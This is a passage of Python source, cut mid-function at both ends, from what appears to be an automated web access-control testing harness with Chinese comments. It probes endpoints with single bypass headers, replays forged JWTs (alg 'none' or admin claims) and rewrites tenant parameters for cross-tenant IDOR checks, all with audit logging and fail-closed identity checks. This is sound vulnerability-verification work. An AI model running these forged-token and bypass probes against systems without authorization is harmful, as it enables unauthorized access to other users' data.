                ok_flag, why_text, source="multi_actor_replay",
            )
        if isinstance(att_obj, dict):
            att_obj["identity_used"] = actor_id
        return att_obj

    def _record_replay_failure(why_text, *, actor_id, error_code="replay_error",
                               status_code=None, body_text="",
                               ev_ref="", ev_refs=None, log_path="", audit_line=0):
        att_fail = _build_att(status_code, body_text, False, why_text, actor_id=actor_id)
        if isinstance(att_fail, dict):
            att_fail["assert_error"] = str(error_code or "replay_error")
            att_fail["assert_tier"] = None
            att_fail["assert_terminal"] = False
            att_fail["assert_passed"] = False
            att_fail["assert_supported"] = False
            att_fail["assert_state"] = "not_evaluated"
            att_fail["assert_reason"] = why_text
            clean_refs = [r for r in (ev_refs or ([ev_ref] if ev_ref else [])) if isinstance(r, str) and r.strip()]
            clean_ref = ev_ref.strip() if isinstance(ev_ref, str) and ev_ref.strip() else (clean_refs[0] if clean_refs else "")
            if clean_ref or clean_refs:
                attach_att(
                    att_fail,
                    ev_ref=clean_ref,
                    ev_refs=clean_refs,
                    log_path=log_path,
                    audit_line=audit_line,
                )
            else:
                att_fail["evidence_ref"] = ""
                att_fail["evidence_refs"] = []
                att_fail["log_path"] = ""
                att_fail["audit_line"] = 0
            _append_attempt(att_fail, attempts_out)
        return None

    try:
        bare = iso_fn("GET", endpoint, timeout=10, verify=False)
    except Exception as exc:                                      # noqa: BLE001
        return _record_replay_failure(
            "匿名基线请求失败：%s" % type(exc).__name__,
            actor_id="anonymous", error_code="bare_request_error",
        )
    try:
        bare_ref, bln, blp = audit_fn(
            rundir, method="GET", url=endpoint, status=bare.status_code,
            body=bare.text or "", identity="anonymous", source="multi_actor_replay",
            extra={"phase": "anonymous_baseline"},
        )
    except Exception as exc:                                      # noqa: BLE001
        return _record_replay_failure(
            "匿名基线审计落盘失败：%s" % type(exc).__name__,
            actor_id="anonymous", error_code="bare_audit_error",
            status_code=getattr(bare, "status_code", None),
            body_text=(getattr(bare, "text", None) or ""),
        )
    if not isinstance(bare_ref, str) or not bare_ref.strip():
        return _record_replay_failure(
            "匿名基线审计未返回有效证据指针，已拒绝评估",
            actor_id="anonymous", error_code="bare_audit_ref_missing",
            status_code=getattr(bare, "status_code", None),
            body_text=(getattr(bare, "text", None) or ""),
        )

    # 1c-0. auth_bypass 绕过头单变量对照：同一 GET 请求仅新增一个不可信客户端头（含 X-HTTP-Method-Override）
    if (
        attack == "auth_bypass"
        and getattr(bare, "status_code", None) in (401, 403)
    ):
        bare_body_norm = (getattr(bare, "text", None) or "").strip()
        for _hname, _hval in _single_bypass_header_variants(endpoint):
            _one_hdrs = {_hname: _hval}
            try:
                _bhr = iso_fn("GET", endpoint, headers=_one_hdrs, timeout=10, verify=False)
            except Exception:                                     # noqa: BLE001
                continue
            if _bhr is None:
                continue
            _bh_st = getattr(_bhr, "status_code", None)
            _bh_text = getattr(_bhr, "text", None) or ""
            if not (isinstance(_bh_st, int) and 200 <= _bh_st < 300):
                continue
            if not _bh_text.strip() or _bh_text.strip() == bare_body_norm:
                continue
            try:
                _bh_ct = _lower_headers(getattr(_bhr, "headers", None)).get("content-type", "")
                _bh_usable, _ = evidence_assert.auth_content_usable(_bh_text, _bh_ct)
            except Exception:                                     # noqa: BLE001
                _bh_usable = False
            if not _bh_usable:
                continue
            try:
                _bh_ref, _bh_ln, _bh_lp = audit_fn(
                    rundir, method="GET", url=endpoint, status=_bh_st,
                    body=auth.redact(_bh_text), identity="anonymous",
                    source="multi_actor_replay",
                    extra={"phase": "bypass_header_single_control", "header": _hname},
                )
            except Exception:                                     # noqa: BLE001
                continue
            if not isinstance(_bh_ref, str) or not _bh_ref.strip():
                continue
            _bh_args = json.dumps(
                {"method": "GET", "url": endpoint, "headers": _one_hdrs},
                ensure_ascii=False,
            )
            _bh_ctx = _build_ctx(
                task, actor_id="anonymous", req_method="GET", req_url=endpoint,
                req_headers=_one_hdrs, resp=_bhr,
                baseline={
                    "actor": "anonymous", "url": endpoint, "method": "GET",
                    "status": getattr(bare, "status_code", None),
                    "request_headers": {},
                    "headers": _lower_headers(getattr(bare, "headers", None)),
                    "body": getattr(bare, "text", None) or "",
                    "evidence_ref": bare_ref,
                },
                contrast={
                    "actor": "anonymous", "url": endpoint, "method": "GET",
                    "status": _bh_st,
                    "headers": _lower_headers(getattr(_bhr, "headers", None)),
                    "body": _bh_text,
                },
                runtime=runtime,
                extra=_own_extra({"bypass_header_control": {"header": _hname, "single_variable": True}}),
            )
            _bh_verdict = _pin_task_resource(
                evidence_assert.assess_evidence(
                    "auth_bypass", _bh_text, _bh_args, _bh_st, "", context=_bh_ctx,
                ),
                endpoint,
            )
            if _bh_verdict.get("tier") not in (
                evidence_assert.TIER_T2, evidence_assert.TIER_T3
            ):
                continue
            _bh_reason = str(_bh_verdict.get("reason") or "")
            _bh_att = _build_att(_bh_st, _bh_text, False, _bh_reason, actor_id="anonymous")
            _bh_att.update(_verdict_attempt_fields(_bh_verdict))
            if isinstance(_bh_att.get("request"), dict):
                _bh_att["request"]["headers"] = dict(_one_hdrs)
            attach_att(_bh_att, ev_ref=_bh_ref.strip(), ev_refs=[bare_ref, _bh_ref.strip()],
                       log_path=_bh_lp, audit_line=_bh_ln)
            if bool(_bh_verdict.get("passed")) and bool(_bh_verdict.get("supported")):
                return _commit_confirmed_finding(
                    task, [_bh_att], attempts_out, attack="auth_bypass",
                    endpoint=endpoint, method="GET",
                    title=f"auth_bypass：{endpoint} 单绕过头 {_hname} 绕过访问控制",
                    model_evidence=_bh_text,
                    request={"method": "GET", "url": endpoint, "headers": dict(_one_hdrs), "body": None},
                    response_short=_bh_text, evidence_ref=_bh_ref.strip(),
                    evidence_refs=[bare_ref, _bh_ref.strip()],
                    source="harness:multi_actor_replay:bypass_header_control",
                    reason=_bh_reason, verdict=_bh_verdict,
                )
            _t2_bh = _t2_finding_for(
                task, _bh_verdict, attack="auth_bypass", endpoint=endpoint, method="GET",
                reason=_bh_reason, evidence_ref=_bh_ref.strip(),
                evidence_refs=[bare_ref, _bh_ref.strip()], body=_bh_text,
                source="harness:multi_actor_replay:bypass_header_control",
            )
            if _t2_bh is not None:
                _project_assert_fields(_bh_att, _t2_bh)
            _append_attempt(_bh_att, attempts_out)
            return _t2_bh

    # 尝试使用已登录会话/低权限会话对比；仅在响应、实际身份与审计引用三者齐备后原子提交。
    ep_origin = contracts.url_origin(endpoint)
    task_auth = runtime.get("task_auth") if isinstance(runtime.get("task_auth"), dict) else {}
    raw_fixed = task.get("identity_id")
    has_fixed = (isinstance(raw_fixed, str) and bool(raw_fixed.strip())) or bool(task.get("pin_session"))
    if (
        attack in ("unauth_access", "auth_bypass")
        and getattr(bare, "status_code", None) in (401, 403)
        and not (has_fixed or task.get("anonymous") or task_auth.get("pin_session") or task_auth.get("auth_conflict"))
        and ep_origin
        and isinstance(auth_ctx, dict)
        and isinstance(auth_ctx.get("identities"), list)
        and os.environ.get("FX_DERIVED_FORGED_REPLAY", "1").strip() != "0"
    ):
        # 捕获的合法 bearer 与本地生成的令牌共用 source，种类以登记时的凭据记录为准。
        checkpoint = state.read(rundir, "checkpoint") if rundir else None
        records = checkpoint.get("derived_verified_artifacts") if isinstance(checkpoint, dict) else None
        issued_ids = {
            row["identity_id"] for row in (records.values() if isinstance(records, dict) else ())
            if isinstance(row, dict) and isinstance(row.get("identity_id"), str)
            and row["identity_id"] and row.get("kind") in ("jwt_secret", "jwt_alg_none")
            and contracts.url_origin(row.get("probe_url")) == ep_origin
        }
        best_forged_jwt = None
        best_forged_alg = ""
        best_forged_score = 0
        for item in auth_ctx.get("identities") or ():
            if not isinstance(item, dict) or item.get("source") != "derived-artifact":
                continue
            if not isinstance(item.get("identity_id"), str) or item["identity_id"] not in issued_ids:
                continue
            item_origin_raw = item.get("origin")
            if not isinstance(item_origin_raw, str) or contracts.url_origin(item_origin_raw) != ep_origin:
                continue
            sess_obj = item.get("session") if isinstance(item.get("session"), dict) else {}
            if sess_obj.get("origin") and contracts.url_origin(str(sess_obj.get("origin"))) != ep_origin:
                continue
            try:
                hdrs_m, _ = auth.materialise(sess_obj)
            except (AttributeError, KeyError, TypeError):
                return _record_replay_failure(
                    "派生身份会话格式无效", actor_id="anonymous",
                    error_code="invalid_derived_session", ev_ref=bare_ref, log_path=blp, audit_line=bln,
                )
            auth_val = next(
                (str(v).strip() for k, v in (hdrs_m or {}).items()
                 if str(k).lower() == "authorization" and isinstance(v, str)),
                "",
            )
            if not auth_val and isinstance(item.get("bearer"), str) and item["bearer"].strip():
                auth_val = "Bearer " + item["bearer"].strip()
            if not auth_val.lower().startswith("bearer "):
                continue
            parts_jwt = auth_val.split(None, 1)[1].strip().split(".")
            if len(parts_jwt) != 3:
                continue
            j_hdr = evidence_assert._b64url_json(parts_jwt[0])
            j_pl = evidence_assert._b64url_json(parts_jwt[1])
            if not isinstance(j_hdr, dict) or not isinstance(j_pl, dict):
                continue
            j_alg = str(j_hdr.get("alg") or "").strip().lower()
            j_role = str(j_pl.get("role") or "").strip().lower()
            is_adm_claim = (
                j_role in ("admin", "superadmin", "root")
                or j_pl.get("is_admin") is True
            )
            if not (j_alg == "none" or is_adm_claim):
                continue
            cand_score = 3 if (is_adm_claim and j_alg != "none") else (2 if is_adm_claim else 1)
            if cand_score > best_forged_score:
                best_forged_score = cand_score
                best_forged_jwt = ".".join(parts_jwt)
                best_forged_alg = j_alg

        allow_forged_replay = bool(best_forged_jwt)
        low_priv_ref = ""
        if (
            allow_forged_replay
            and best_forged_alg != "none"
            and os.environ.get("FX_DERIVED_LOW_PRIV_GATE", "1").strip() != "0"
        ):
            import slot_asserts as _sa_lp
            low_priv_cands: list[tuple[str, dict[str, str]]] = []
            for lp_id, _item, lp_hdrs_raw, lp_cookies_raw in _iter_materialised_origin_identities(
                auth_ctx, ep_origin, include_derived=False
            ):
                lp_actor = _actor_dict(lp_id, runtime, origin=ep_origin)
                lp_role = str(lp_actor.get("role") or "").strip().lower()
                if lp_actor.get("conflicts") or lp_role in _sa_lp._ADMIN_ROLES:
                    continue
                lp_hdrs = {str(k): str(v) for k, v in lp_hdrs_raw.items() if isinstance(v, str) and v}
                if not lp_role:
                    jwt_role, is_adm = _jwt_role_from_headers(lp_hdrs)
                    if jwt_role in _sa_lp._ADMIN_ROLES or is_adm:
                        continue
                if not any(k.lower() == "cookie" for k in lp_hdrs) and lp_cookies_raw:
                    c_pairs = [
                        f"{c['name']}={c['value']}"
                        for c in lp_cookies_raw
                        if isinstance(c, dict) and c.get("name")
                        and isinstance(c.get("value"), str) and c["value"]
                        and c["value"] != "<redacted>" and _cookie_applies_to_url(c, endpoint)
                    ]
                    if c_pairs:
                        lp_hdrs["Cookie"] = "; ".join(c_pairs)
                if lp_hdrs:
                    low_priv_cands.append((lp_id, lp_hdrs))

            if low_priv_cands:
                lp_id, lp_hdrs = low_priv_cands[0]
                try:
                    lp_resp = iso_fn("GET", endpoint, headers=lp_hdrs, timeout=10, verify=False)
                except Exception:                                 # noqa: BLE001
                    allow_forged_replay = False
                    lp_resp = None
                if lp_resp is None:
                    allow_forged_replay = False
                else:
                    lp_st = getattr(lp_resp, "status_code", None)
                    lp_body_raw = getattr(lp_resp, "text", None)
                    lp_text = lp_body_raw if isinstance(lp_body_raw, str) else ""
                    try:
                        lp_ref_raw, _lpln, _lplp = audit_fn(
                            rundir, method="GET", url=endpoint, status=lp_st,
                            body=auth.redact(lp_text), identity=lp_id, source="multi_actor_replay",
                            extra={"phase": "derived_low_priv_check"},
                        )
                        low_priv_ref = lp_ref_raw.strip() if isinstance(lp_ref_raw, str) else ""
                    except Exception:                             # noqa: BLE001
                        allow_forged_replay = False
                    if lp_st not in (401, 403):
                        # 普通低权身份本身即可访问（或端点非权限拒绝），不构成派生高权令牌的特权突破
                        allow_forged_replay = False

        if best_forged_jwt and allow_forged_replay:
            raw_forged_hdrs = {"Authorization": "Bearer " + best_forged_jwt}
            try:
                forged_resp = iso_fn("GET", endpoint, headers=raw_forged_hdrs, timeout=10, verify=False)
            except Exception as exc:                              # noqa: BLE001
                return _record_replay_failure(
                    "派生身份请求失败：%s" % type(exc).__name__, actor_id="anonymous",
                    error_code="derived_request_error", ev_ref=bare_ref, log_path=blp, audit_line=bln,
                )
            if forged_resp is not None:
                f_st = getattr(forged_resp, "status_code", None)
                f_body_raw = getattr(forged_resp, "text", None)
                f_text = f_body_raw if isinstance(f_body_raw, str) else ""
                safe_text = auth.redact(f_text.replace(best_forged_jwt, "<redacted>"))
                try:
                    f_ref, fln, flp = audit_fn(
                        rundir, method="GET", url=endpoint, status=f_st,
                        body=safe_text, identity="anonymous", source="multi_actor_replay",
                        extra={"phase": "derived_forged_replay"},
                    )
                except Exception as exc:                          # noqa: BLE001
                    return _record_replay_failure(
                        "派生身份响应审计失败：%s" % type(exc).__name__, actor_id="anonymous",
                        error_code="derived_audit_error", ev_ref=bare_ref, log_path=blp, audit_line=bln,
                    )
                if not isinstance(f_ref, str) or not f_ref.strip():
                    return _record_replay_failure(
                        "派生身份响应缺少审计指针", actor_id="anonymous",
                        error_code="derived_audit_ref_missing", ev_ref=bare_ref, log_path=blp, audit_line=bln,
                    )
                f_ct = _lower_headers(getattr(forged_resp, "headers", None)).get("content-type", "")
                try:
                    f_usable, _ = evidence_assert.auth_content_usable(f_text, f_ct)
                except Exception:                                 # noqa: BLE001
                    f_usable = False
                if (
                    isinstance(f_st, int)
                    and not isinstance(f_st, bool)
                    and 200 <= f_st < 300
                    and f_usable
                    and (not f_text.strip() or f_text.strip() != (getattr(bare, "text", None) or "").strip())
                ):
                    f_ctx = _build_ctx(
                        task, actor_id="anonymous", req_method="GET", req_url=endpoint,
                        req_headers=raw_forged_hdrs, resp=forged_resp,
                        baseline={
                            "actor": "anonymous", "url": endpoint, "method": "GET",
                            "status": bare.status_code,
                            "headers": _lower_headers(getattr(bare, "headers", None)),
                            "body": bare.text or "",
                        },
                        contrast={
                            "actor": "anonymous", "url": endpoint, "method": "GET",
                            "status": f_st,
                            "headers": _lower_headers(getattr(forged_resp, "headers", None)),
                            "body": f_text,
                        },
                        runtime=runtime,
                        extra=_own_extra(),
                    )
                    f_verdict = evidence_assert.assess_evidence(
                        "unauth_access",
                        f_text,
                        json.dumps({"url": endpoint, "headers": raw_forged_hdrs}, ensure_ascii=False),
                        f_st,
                        "",
                        context=f_ctx,
                        proposition={"principal": "anonymous", "action": "GET", "resource": endpoint},
                    )
                    f_verdict = _pin_task_resource(f_verdict, endpoint)
                    if bool(f_verdict.get("passed")) and bool(f_verdict.get("supported")):
                        f_reason = str(f_verdict.get("reason") or "")
                        safe_hdrs = auth.redact(raw_forged_hdrs)
                        ev_refs_f = [r for r in dict.fromkeys((bare_ref, low_priv_ref, f_ref.strip())) if r]
                        f_att = _build_att(f_st, safe_text, True, f_reason, actor_id="anonymous")
                        if isinstance(f_att.get("request"), dict):
                            f_att["request"]["headers"] = safe_hdrs
                        f_att.update(_verdict_attempt_fields(f_verdict))
                        attach_att(
                            f_att, ev_ref=f_ref.strip(), ev_refs=ev_refs_f,
                            log_path=flp, audit_line=fln,
                        )
                        _f_rec_out = {
                            "result_head": json.dumps({"body_head": safe_text[:600]}, ensure_ascii=False),
                            "evidence_body": "",
                        }
                        _f_out_ref = f_ref.strip()
                        return _commit_confirmed_finding(
                            task, [f_att], attempts_out, attack=attack, endpoint=endpoint, method="GET",
                            title=f"{attack}：{endpoint}（{f_reason[:80]}）", model_evidence=safe_text,
                            request={"method": "GET", "url": endpoint, "headers": safe_hdrs, "body": None},
                            response_short=safe_text, evidence_ref=_f_out_ref, evidence_refs=ev_refs_f,
                            source="harness:multi_actor_replay", reason=f_reason, verdict=f_verdict,
                            outputs_dict=(outputs.extract_from_record(_f_rec_out, _f_out_ref) if _f_out_ref else {}),
                        )
    orig_id = task_auth.get("identity_id")
    contrast_id = "anonymous"
    contrast_resp = bare
    contrast_ref = bare_ref
    contrast_ln, contrast_lp = bln, blp
    sessions = dict(task_auth.get("sessions")) if isinstance(task_auth.get("sessions"), dict) else {}
    non_anon = [k for k in sessions if k != "anonymous"]
    # 非固定身份且非显式匿名的 idor/func_authz 任务缺失会话时，从 auth_context 补齐同源会话。
    _orig_task_sessions = task_auth.get("sessions") if isinstance(task_auth, dict) else None
    _patched_task_sessions = False
    if (
        attack in ("func_authz", "idor")
        and not non_anon
        and not has_fixed
        and not task.get("anonymous")
        and not task_auth.get("auth_conflict")
        and ep_origin
        and isinstance(auth_ctx, dict)
    ):
        for iid, item, hdrs_m, cookies_m in _iter_materialised_origin_identities(
            auth_ctx, ep_origin, check_sess_origin=False
        ):
            if hdrs_m or cookies_m:
                sessions[iid] = {
                    "origin": ep_origin, "headers": hdrs_m, "cookies": cookies_m,
                    "pin_session": False, "login": item.get("login") or {},
                }
        non_anon = [k for k in sessions if k != "anonymous"]
        if non_anon and isinstance(task_auth, dict):
            _patched_task_sessions = True

    picked_id = None
    ref_actor_id = None
    clean_non_anon = []
    if attack in ("func_authz", "idor") and non_anon:
        import slot_asserts as _sa
        if has_fixed:
            fixed_id = raw_fixed.strip() if isinstance(raw_fixed, str) and raw_fixed.strip() else orig_id
            if not fixed_id or fixed_id not in non_anon:
                return _record_replay_failure(
                    "固定身份/会话固定任务未在已装配会话中找到指定主体（%s），已拒绝切换其他身份" % (fixed_id or "none"),
                    actor_id=str(fixed_id or "anonymous"), error_code="fixed_identity_unavailable",
                    ev_ref=bare_ref, ev_refs=[r for r in (bare_ref,) if r],
                    log_path=blp, audit_line=bln,
                )
            if _actor_dict(fixed_id, runtime, origin=ep_origin).get("conflicts"):
                return _record_replay_failure(
                    "固定主体（%s）存在角色/租户声明冲突，已拒绝对照重放" % fixed_id,
                    actor_id=fixed_id, error_code="identity_claims_conflict",
                    ev_ref=bare_ref, ev_refs=[r for r in (bare_ref,) if r],
                    log_path=blp, audit_line=bln,
                )
            picked_id = fixed_id
        else:
            # 排除存在声明冲突的候选身份
            clean_non_anon = [
                iid for iid in non_anon
                if not _actor_dict(iid, runtime, origin=ep_origin).get("conflicts")
            ]
            if not clean_non_anon:
                return _record_replay_failure(
                    "全部已装配主体均存在声明冲突，已拒绝对照重放",
                    actor_id="anonymous", error_code="identity_claims_conflict",
                    ev_ref=bare_ref, ev_refs=[r for r in (bare_ref,) if r],
                    log_path=blp, audit_line=bln,
                )
            if attack == "func_authz":
                # 优先选择非管理角色的低权限主体做垂直越权对照；绝不误用高权限主体冒充低权限重放。
                low_priv = [
                    iid for iid in clean_non_anon
                    if str(_actor_dict(iid, runtime, origin=ep_origin).get("role") or "").lower() not in _sa._ADMIN_ROLES
                ]
                picked_id = low_priv[-1] if low_priv else clean_non_anon[-1]
                # 另选一个不同角色/高权主体作三方 diff 参考（actor_a）
                high_priv = [iid for iid in clean_non_anon if iid != picked_id and iid not in low_priv]
                others = [iid for iid in clean_non_anon if iid != picked_id]
                ref_actor_id = high_priv[0] if high_priv else (others[0] if others else None)
            elif attack == "idor":
                prepared_contrast = task_auth.get("contrast") if isinstance(task_auth.get("contrast"), (list, tuple)) else []
                if prepared_contrast and isinstance(prepared_contrast[0], str) and prepared_contrast[0] in clean_non_anon:
                    picked_id = prepared_contrast[0]
                    if len(prepared_contrast) >= 2 and isinstance(prepared_contrast[1], str) and prepared_contrast[1] in clean_non_anon and prepared_contrast[1] != picked_id:
                        ref_actor_id = prepared_contrast[1]
                else:
                    prov = task.get("l0_provenance") if isinstance(task.get("l0_provenance"), dict) else {}
                    obs_by = str(prov.get("observed_by") or "").strip()
                    obs_team = str(prov.get("source_identity_team") or "").strip().lower()
                    owner_ident_sel = ""
                    owner_team_sel = ""
                    if isinstance(l0_ownership_index, dict):
                        _own_entry = ownership.lookup_ownership_for_url(l0_ownership_index, endpoint)
                        if isinstance(_own_entry, dict):
                            for _obs in _own_entry.get("observations") or ():
                                if not isinstance(_obs, dict) or _obs.get("public") is True:
                                    continue
                                if _obs.get("owner"):
                                    owner_ident_sel = _find_identity_for_owner(
                                        str(_obs.get("owner")).strip(), auth_ctx, ep_origin,
                                    ) or ""
                                    owner_team_sel = str(_obs.get("team") or "").strip().lower()
                                    break
                    eff_obs_by = owner_ident_sel or obs_by
                    eff_obs_team = owner_team_sel or obs_team
                    if eff_obs_by or eff_obs_team:
                        low_non_anon = [
                            iid for iid in clean_non_anon
                            if str(_actor_dict(iid, runtime, origin=ep_origin).get("role") or "").strip().lower()
                            not in _sa._ADMIN_ROLES
                        ]
                        pool = low_non_anon or clean_non_anon
                        cross_team = [
                            iid for iid in pool
                            if iid != eff_obs_by and eff_obs_team
                            and str(_actor_dict(iid, runtime, origin=ep_origin).get("team") or "").strip().lower() not in ("", eff_obs_team)
                        ]
                        other_actor = [iid for iid in pool if iid != eff_obs_by]
                        if cross_team:
                            picked_id = cross_team[0]
                        elif other_actor:
                            picked_id = other_actor[0]
                    if not picked_id:
                        picked_id = orig_id if orig_id in clean_non_anon else clean_non_anon[0]
                if not ref_actor_id:
                    prov = task.get("l0_provenance") if isinstance(task.get("l0_provenance"), dict) else {}
                    obs_by = str(prov.get("observed_by") or "").strip()
                    owner_ref_id = ""
                    if isinstance(l0_ownership_index, dict):
                        _own_entry2 = ownership.lookup_ownership_for_url(l0_ownership_index, endpoint)
                        if isinstance(_own_entry2, dict):
                            for _obs2 in _own_entry2.get("observations") or ():
                                if not isinstance(_obs2, dict) or _obs2.get("public") is True:
                                    continue
                                if _obs2.get("owner"):
                                    owner_ref_id = _find_identity_for_owner(
                                        str(_obs2.get("owner")).strip(), auth_ctx, ep_origin,
                                    ) or ""
                                    break
                    if owner_ref_id and owner_ref_id in clean_non_anon and owner_ref_id != picked_id:
                        ref_actor_id = owner_ref_id
                    elif obs_by and obs_by in clean_non_anon and obs_by != picked_id:
                        ref_actor_id = obs_by
                    else:
                        others = [iid for iid in clean_non_anon if iid != picked_id]
                        p_team_l = str(_actor_dict(picked_id, runtime, origin=ep_origin).get("team") or "").strip().lower()
                        diff_team_others = [
                            iid for iid in others
                            if p_team_l
                            and str(_actor_dict(iid, runtime, origin=ep_origin).get("team") or "").strip().lower()
                            not in ("", p_team_l)
                        ]
                        ref_actor_id = diff_team_others[0] if diff_team_others else (others[0] if others else None)

    replay_url = endpoint
    if (
        attack == "idor"
        and picked_id
        and ep_origin
        and not task.get("anonymous")
        and isinstance(l0_ownership_index, dict)
    ):
        need_cross_cand = contracts.has_placeholders(endpoint)
        if not need_cross_cand:
            cur_own_entry = ownership.lookup_ownership_for_url(l0_ownership_index, endpoint)
            if isinstance(cur_own_entry, dict):
                for _c_obs in cur_own_entry.get("observations") or ():
                    if isinstance(_c_obs, dict) and _c_obs.get("owner") and not _c_obs.get("public"):
                        _c_owner_iid = _find_identity_for_owner(
                            str(_c_obs.get("owner")).strip(), auth_ctx, ep_origin,
                        )
                        if _c_owner_iid == picked_id or _owner_matches_actor(_c_obs.get("owner"), picked_id):
                            need_cross_cand = True
                        break
        if need_cross_cand:
            cross_cands = _cross_identity_candidate_urls(
                endpoint, l0_ownership_index, current_actor=picked_id, limit=4,
            )
            if cross_cands:
                replay_url = cross_cands[0]
    if (
        attack == "idor"
        and picked_id
        and ep_origin
        and not task.get("anonymous")
        and os.environ.get("FX_TENANT_PARAM_REPLAY", "1").strip() != "0"
    ):
        actor_team = str(_actor_dict(picked_id, runtime, origin=ep_origin).get("team") or "").strip()
        peer_team = ""
        if actor_team:
            if ref_actor_id:
                cand_pt = str(_actor_dict(ref_actor_id, runtime, origin=ep_origin).get("team") or "").strip()
                if cand_pt and cand_pt.lower() != actor_team.lower():
                    peer_team = cand_pt
            if not peer_team:
                for iid in clean_non_anon:
                    if iid == picked_id:
                        continue
                    cand_pt = str(_actor_dict(iid, runtime, origin=ep_origin).get("team") or "").strip()
                    if cand_pt and cand_pt.lower() != actor_team.lower():
                        peer_team = cand_pt
                        if not ref_actor_id and not has_fixed:
                            ref_actor_id = iid
                        break
            if not peer_team and isinstance(auth_ctx, dict):
                for item in auth_ctx.get("identities") or ():
                    if not isinstance(item, dict):
                        continue
                    cand_iid = str(item.get("identity_id") or "").strip()
                    if not cand_iid or cand_iid in ("anonymous", picked_id):
                        continue
                    item_org = contracts.url_origin(str(item.get("origin") or auth_ctx.get("origin") or ""))
                    if item_org != ep_origin:
                        continue
                    if not (
                        auth._is_verified_record(item.get("verified"))
                        or item.get("source") in ("human-hot-inject", "derived-artifact")
                    ):
                        continue
                    cand_actor = _actor_dict(cand_iid, runtime, origin=ep_origin)
                    if cand_actor.get("conflicts"):
                        continue
                    cand_pt = str(cand_actor.get("team") or "").strip()
                    if cand_pt and cand_pt.lower() != actor_team.lower():
                        peer_team = cand_pt
                        break
        if actor_team and peer_team:
            try:
                sp_ep = urllib.parse.urlsplit(endpoint)
                q_pairs = urllib.parse.parse_qsl(sp_ep.query, keep_blank_values=True)
            except ValueError:
                sp_ep = None
                q_pairs = []
            if sp_ep is not None:
                tenant_key_set = {k.lower() for k in evidence_assert._TENANT_KEYS}
                already_foreign = any(
                    k.lower() in tenant_key_set
                    and (v or "").strip()
                    and (v or "").strip().lower() != actor_team.lower()
                    for k, v in q_pairs
                )
                if not already_foreign:
                    rewritten = False
                    new_q_pairs = []
                    for k, v in q_pairs:
                        if (
                            not rewritten
                            and k.lower() in tenant_key_set
                            and (not (v or "").strip() or (v or "").strip().lower() == actor_team.lower())
                        ):
                            new_q_pairs.append((k, peer_team))
                            rewritten = True
                        else:
                            new_q_pairs.append((k, v))
                    if not rewritten:
                        rc_obj = task.get("request_contract") if isinstance(task.get("request_contract"), dict) else {}
                        declared_q = list(rc_obj.get("query_params") or ()) + list(task.get("focus_params") or ())
                        for dk in declared_q:
                            if isinstance(dk, str) and dk.strip().lower() in tenant_key_set:
                                new_q_pairs.append((dk.strip(), peer_team))
                                rewritten = True
                                break
                    if rewritten:
                        cand_replay_url = urllib.parse.urlunsplit((
                            sp_ep.scheme,
                            sp_ep.netloc,
                            sp_ep.path,
                            urllib.parse.urlencode(new_q_pairs, doseq=True),
                            "",
                        ))
                        if (
                            contracts.url_origin(cand_replay_url) == ep_origin
                            and not contracts.has_ambiguous_url_syntax(cand_replay_url)
                        ):
                            replay_url = cand_replay_url

    if replay_url != endpoint:
        try:
            rb_bare = iso_fn("GET", replay_url, timeout=10, verify=False)
            rb_ref, rbln, rblp = audit_fn(
                rundir, method="GET", url=replay_url, status=rb_bare.status_code,
                body=rb_bare.text or "", identity="anonymous", source="multi_actor_replay",
                extra={"phase": "anonymous_tenant_baseline"},
            )
            if isinstance(rb_ref, str) and rb_ref.strip():
                bare = rb_bare
                bare_ref, bln, blp = rb_ref.strip(), rbln, rblp
        except Exception:                                         # noqa: BLE001
            pass

    if picked_id:
        prev_identity = tools.identity_snapshot()[1]
        if _patched_task_sessions and isinstance(task_auth, dict):
            task_auth["sessions"] = dict(sessions)
        try:
            tools.set_identity(picked_id, sessions=sessions)
            try:
                new_resp = req_fn("GET", replay_url, identity=picked_id, timeout=10, allow_redirects=False)
            except TypeError:
                new_resp = req_fn("GET", replay_url, timeout=10, allow_redirects=False)
        except Exception as exc:                                  # noqa: BLE001
            return _record_replay_failure(
                "多身份对照重放请求失败（%s）：%s" % (picked_id, type(exc).__name__),
                actor_id=picked_id, error_code="contrast_request_error",
                ev_ref=bare_ref, ev_refs=[r for r in (bare_ref,) if r],
                log_path=blp, audit_line=bln,
            )
        finally:
            if _patched_task_sessions and isinstance(task_auth, dict):
                task_auth["sessions"] = _orig_task_sessions
            if orig_id and orig_id in sessions:
                tools.set_identity(orig_id, sessions=sessions)
            elif prev_identity and prev_identity in sessions:
                tools.set_identity(prev_identity, sessions=sessions)
            else:
                tools.set_identity("anonymous")

        # 必须以响应携带的实际执行身份记账与断言；缺失 identity_used 一律 fail-closed 拒绝归因。
        actual_used = getattr(new_resp, "identity_used", None)
        if not isinstance(actual_used, str) or not actual_used.strip():
            return _record_replay_failure(
                "多身份对照重放响应缺少实际执行身份（identity_used），已拒绝归因",
                actor_id="unknown", error_code="missing_identity_used",
                status_code=getattr(new_resp, "status_code", None),
                body_text=(getattr(new_resp, "text", None) or ""),
                ev_ref=bare_ref, ev_refs=[r for r in (bare_ref,) if r],
                log_path=blp, audit_line=bln,
            )
        used_id = actual_used.strip()
        try:
            new_ref, new_ln, new_lp = audit_fn(
                rundir, method="GET", url=replay_url, status=new_resp.status_code,
                body=new_resp.text or "", identity=used_id, source="multi_actor_replay",
                extra={"phase": "low_priv_replay" if attack == "func_authz" else "idor_auth_replay"},
            )
        except Exception as exc:                                  # noqa: BLE001
            return _record_replay_failure(
                "多身份对照重放审计落盘失败（%s）：%s" % (used_id, type(exc).__name__),
                actor_id=used_id, error_code="contrast_audit_error",
                status_code=getattr(new_resp, "status_code", None),
                body_text=(getattr(new_resp, "text", None) or ""),
                ev_ref=bare_ref, ev_refs=[r for r in (bare_ref,) if r],
                log_path=blp, audit_line=bln,
            )
        if not isinstance(new_ref, str) or not new_ref.strip():
            return _record_replay_failure(
                "多身份对照重放审计未返回有效证据指针（%s），已拒绝归因" % used_id,
                actor_id=used_id, error_code="contrast_audit_ref_missing",
                status_code=getattr(new_resp, "status_code", None),
                body_text=(getattr(new_resp, "text", None) or ""),
                ev_ref=bare_ref, ev_refs=[r for r in (bare_ref,) if r],
                log_path=blp, audit_line=bln,
            )
        # 固定身份/pin_session 任务若实际执行身份与预期不一致，在落盘实际响应审计后立即 fail-closed 拒绝归因
        raw_fixed_id = task.get("identity_id")
        strict_identity = (isinstance(raw_fixed_id, str) and bool(raw_fixed_id.strip())) or bool(task.get("pin_session"))
        identity_mismatched = bool(picked_id and used_id != picked_id)
        if identity_mismatched and strict_identity:
            return _record_replay_failure(
